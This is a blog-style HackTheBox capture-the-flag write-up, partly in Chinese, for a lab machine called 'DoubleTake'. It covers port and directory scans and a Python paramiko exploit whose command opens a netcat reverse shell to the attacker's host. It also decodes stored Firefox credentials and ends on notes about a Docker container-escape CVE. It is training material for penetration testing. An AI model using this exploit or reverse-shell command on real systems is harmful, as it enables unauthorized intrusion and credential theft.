---
layout: post
title: "HackTheBox - DoubleTake"
date: 2026-11-26
category: "Security Practice｜HackTheBox｜Linux Machines"
tags: [HackTheBox, CTF, Linux, Write Up, Penetration Testing, Practice]
draft: false
toc: true
comments: true
published: true
---

# HackTheBox - DoubleTake

<!-- more -->

## Port Scan

```bash
$ nmap -p22,80 -sC -sV 10.129.213.254
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-24 01:46 -0500
Nmap scan report for 10.129.213.254
Host is up (0.27s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
| http-auth:
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_  Basic realm=Zentara
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.89 seconds

$ nmap -sU -top-ports 100 10.129.213.254
sh: 0: getcwd() failed: No such file or directory
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-24 01:48 -0500
Nmap scan report for 10.129.213.254
Host is up (0.23s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE
68/udp open|filtered dhcpc

Nmap done: 1 IP address (1 host up) scanned in 110.24 seconds
```

## Directory Scanning

```bash
$ dirsearch -u "http://10.129.216.118"

  _|. _ _  _  _  _ _|_    v0.4.4
 (_||| _) (/_(_|| (_| )

Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12295

Target: http://10.129.216.118/

[02:49:05] Scanning:
[02:49:42] 405 -   153B - /api/chat
[02:49:56] 401 -     0B - /deploy
[02:49:57] 401 -     0B - /docs
[02:50:02] 401 -     0B - /files
[02:50:31] 401 -     0B - /settings
[02:50:35] 401 -     0B - /status
[02:50:35] 401 -     0B - /status?full=true
[02:50:41] 401 -     0B - /usage

Task Completed
```

## 找 CVE

![alt text](/assets/posts/HackTheBox/HTB-DoubleTake-CVE.png)

腳本如下

```python
import paramiko, sys
host, lhost, lport = sys.argv[1], sys.argv[2], sys.argv[3]
t = paramiko.Transport((host, 22)); t.start_client()
pw = "A" * 300
for i in range(6):
    try:
        t.auth_password("alpine", pw)
        if t.is_authenticated(): break
    except paramiko.AuthenticationException:
        pass
ch = t.open_session()
ch.exec_command(f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f")
```

拿 reverse shell

```bash
$ python sshole.py 10.129.216.118 10.10.15.125 4444
$ rlwrap -cAr nc -nvlp 4444
listening on [any] 4444 ...
connect to [10.10.15.125] from (UNKNOWN) [10.129.216.118] 39055
/bin/sh: can't access tty; job control turned off
~ $ whoami
alpine
```

## 找 cred.

```bash
~/.mozilla/firefox/zentara.default $ ll
total 88
drwxr-sr-x    2 alpine   alpine        4096 Nov 10 20:15 .
drwxr-sr-x    3 alpine   alpine        4096 Nov 10 20:15 ..
-rw-------    1 alpine   alpine       28672 Nov 10 20:15 cert9.db
-rw-------    1 alpine   alpine       36864 Nov 10 20:15 key4.db
-rw-r--r--    1 alpine   alpine         487 Nov 10 20:15 logins.json
-rw-------    1 alpine   alpine         456 Nov 10 20:15 pkcs11.txt
-rw-r--r--    1 alpine   alpine         182 Nov 10 20:15 prefs.js
-rw-r--r--    1 alpine   alpine           2 Nov 10 20:15 signedInUser.json
~/.mozilla/firefox/zentara.default $ cat logins.json
{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}
```

找到 base64 cred. 為: `Ym9i:Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==`

```bash
$ echo 'Ym9i' | base64 -d
bob
$ echo 'Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==' | base64 -d
CorrectHorseBatteryStaple
$ sshpass -p CorrectHorseBatteryStaple ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null bob@10.129.216.118
7f906e0ee8ec:~$ cat user.txt
bbf13c5c690fcd6d0a27591b20ca3391
```

## Recon

由於機器沒有 bash ，所以大部分的工具都不能用，不過他還有一個 80 Web 可以看

- Directory Scanning

  ```bash
  $ dirsearch -u http://10.129.229.119 -r -w /usr/share/wordlists/dirb/common.txt -H "Authorization: Basic Ym9iOkNvcnJlY3RIb3JzZUJhdHRlcnlTdGFwbGU="

  _|. _ _  _  _  _ _|_    v0.4.4
  (_||| _) (/_(_|| (_| )

  Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 4613

  Target: http://10.129.229.119/

  [01:22:16] Scanning:
  [01:22:22] 200 -    8KB - /agents
  [01:22:29] 200 -    7KB - /deploy
  [01:22:30] 200 -    8KB - /docs
  [01:22:32] 200 -    5KB - /files
  [01:22:49] 200 -    3KB - /settings
  [01:22:51] 200 -    3KB - /status
  [01:22:54] 200 -    6KB - /usage

  Task Completed
  ```

- 實際查看 Status 會發現是在 docker 中並且版本是 `29.5.0` → 可以對應到 CVE-2026-41567

  > 29.5.1 之前的 Docker 在解壓縮上傳的壓縮檔時，會用 daemon 權限（root）執行壓縮檔裡帶的解壓程式。

  ![](/assets/posts/HackTheBox/DoubleTake-Web-Status.png)

- 查看 /deploy 會發現有一個上傳頁面可以上傳壓縮檔 → 剛好對應前面提到的 CVE
  ![](/assets/posts/HackTheBox/DoubleTake-Web-Deploy.png)
- 從 container 逃到 host root
